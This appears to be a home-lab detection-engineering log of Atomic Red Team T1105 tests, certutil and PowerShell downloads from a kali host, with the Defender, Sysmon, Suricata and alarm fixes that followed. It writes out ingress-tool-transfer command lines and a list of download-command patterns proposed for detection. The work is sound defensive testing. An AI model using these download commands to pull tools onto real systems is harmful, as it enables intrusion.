# Test T1105-7: certutil download (urlcache) (2026-12-17)

**Technique:** T1105 Ingress Tool Transfer (Command and Control)
**Atomic test:** T1105-7, GUID dd3b61dd-7bbc-48cd-ab51-49ad1a776df0
**Changed to be realistic:** downloads from **kali** instead of GitHub (win-target's internet goes through its
NAT card, which Suricata does not watch). On kali: `~/tools-demo/tool.txt` (one harmless line), a TEMPORARY ufw
rule `allow proto tcp from 192.168.50.10 to any port 8000`, and `python3 -m http.server 8000 --bind 192.168.50.50`.
On win-target: `-InputArgs @{ remote_file = "http://192.168.50.50:8000/tool.txt"; local_path = "$env:TEMP\tool.txt" }`.

## Run 1 - 20:48:54: PREVENTED by Microsoft Defender
- Atomic: `Exception calling "Start": "Access is denied"` - the command never started; kali's server saw no
  request; no file in Temp.
- `Get-MpThreatDetection` on win-target: 20:48:56, **Trojan:Win32/Ceprolad.A** (Defender's name for certutil
  abuse), ActionSuccess True.
- **But the SOC was blind:** Defender's log was not collected (a known gap in the coverage map) - no alarm, no
  AI, no IRIS, no Discord. Nobody would have known an attack was just stopped.

## Fix
1. Forwarder: `configs/splunk-uf/inputs.conf` + `[WinEventLog://Microsoft-Windows-Windows Defender/Operational]`
   -> `index=wineventlog` (backup `inputs.conf.bak-2026-12-17` on win-target, forwarder restarted). The whole
   channel arrived: exactly ONE 1116 + ONE 1117 ever (this test); normal: scans, heartbeats, definition updates,
   **5007 x47 settings changes** (to sort out before T1562.001).
   Fields: `Threat_Name`, `Severity_Name`, `Action_Name`, `Path` = `CmdLine:_<the full blocked command>`
   (with kali's address), `Detection_User` SYSTEM (= Defender).
2. New alarm **`Defender detected a threat`** (1116 / 1117 / 1118 / 1119 action FAILED):
   `detections/defender-threat-detected.md`, `playbooks/defender-threat.md`, triage rule in `middleware/main.py`.

## Run 2 - 21:05:45 (with the new alarm)
Blocked again (1116 at 21:05:47, 1117 Remove at 21:06:02, in Splunk within seconds) -> card **#43 "Defender
detected a threat on win-target"**: High / Escalate, "A Trojan:Win32/Ceprolad.A was detected and removed by
Defender on win-target at 2026-12-17 21:05:47". Next step: find the parent of the blocked command.
- Missing in the summary: WHAT was blocked (a download from 192.168.50.50 = kali) -> playbook made stricter.

## Result
**✅ prevented + now alerted** (Defender blocks certutil downloads; the SOC now sees every Defender detection).
~~Still to test: a download Defender does NOT block (PowerShell), for the Sysmon side of T1105.~~ Done in T1105-29 below: Defender allowed it, Sysmon 1 and 3 recorded it, Suricata v3 alerted (card #45).

---

# Test T1105-29: iwr / Invoke-WebRequest download (same night) - the case Defender ALLOWS

**Atomic test:** T1105-29, GUID c01cad7f-7a4c-49df-985e-b190dcf6a279 - `powershell.exe iwr -URI ... -Outfile ...
-UseBasicParsing` through cmd.exe. Run with `-InputArgs @{ remote_file = "http://192.168.50.50:8000/tool.txt";
local_path = "%temp%\tool.txt" }`. Its cleanup only deletes Atomic-license.txt - delete tool.txt by hand.

## Run 1 - 21:16:33: allowed by Defender, seen by three sensors
| Time | Sensor | What |
| --- | --- | --- |
| 21:16:33.943 | Sysmon 1 | `cmd.exe /c powershell.exe iwr -URI http://192.168.50.50:8000/tool.txt -Outfile %temp%\tool.txt` |
| 21:16:34.376 | Sysmon 1 | `powershell.exe iwr -URI http://192.168.50.50:8000/tool.txt -Outfile C:\Users\labadmin\AppData\Local\Temp\tool.txt` |
| 21:16:39.406 | Suricata http | `GET /tool.txt`, user agent `WindowsPowerShell/5.1` |
| 21:16:39.406 | Suricata alerts | **ET INFO Observed WindowsPowerShell/5.1 User Agent Usage** + **ET INFO Windows Powershell User-Agent Usage** |
| 21:16:40.233 | Sysmon 3 | `powershell.exe -> 192.168.50.50:8000` |
- No Sysmon 11 for tool.txt: the Sysmon config records only certain file types (programs, scripts, documents),
  not .txt. A real tool (.exe, .ps1) would be recorded.
- Card **#44** "Suricata network alert on kali": **wrong** - "kali scanned win-target on port 8000", next step on
  kali. The PowerShell user-agent rules fitted no kind (C2 / exploit / scan) -> "other" -> named the target.

## Fix: Suricata alarm v3
New kind **download** (user-agent / PowerShell / curl / wget / certutil / BITS / executable-download rules), host =
the SOURCE (the machine that downloaded). Order: C2 -> exploit -> scan -> download -> other (nmap's "ET SCAN ...
User-Agent" rules stay scans). Playbook: write "scan" only when kind is scan; respect the direction; a download
section (MITRE T1105). Checked with `| savedsearch` on run 1: host win-target, kind download, the SOURCE.

## Run 2 - 22:11:53 (with v3)
Card **#45 "Suricata network alert on win-target"**: Medium / Need more data, "win-target downloaded /tool.txt
from kali with PowerShell on 2026-12-17 22:11:55". Next step: a Sysmon search on win-target for the download
command. (Discord ate the `*` wildcards of that search - copy searches from IRIS or the playbook.)

## Clean-up
kali: server stopped (Ctrl+C), `sudo ufw delete allow proto tcp from 192.168.50.10 to any port 8000`,
`rm -r ~/tools-demo`. win-target: `Remove-Item $env:TEMP\tool.txt`.

## Result for T1105
**✅ caught both ways:** certutil is PREVENTED by Defender and now alerted (Defender alarm, card #43); a PowerShell
download Defender allows is caught on the network (Suricata v3, card #45).
**Gap:** a download over HTTPS or from the internet (NAT card) is invisible to Suricata - then only Sysmon 1 / 3
see it, and no alarm watches download commands yet. Idea: "built-in tool runs a download command" (iwr,
Invoke-WebRequest, DownloadFile/String, curl, bitsadmin /transfer, certutil -urlcache) after a baseline check.
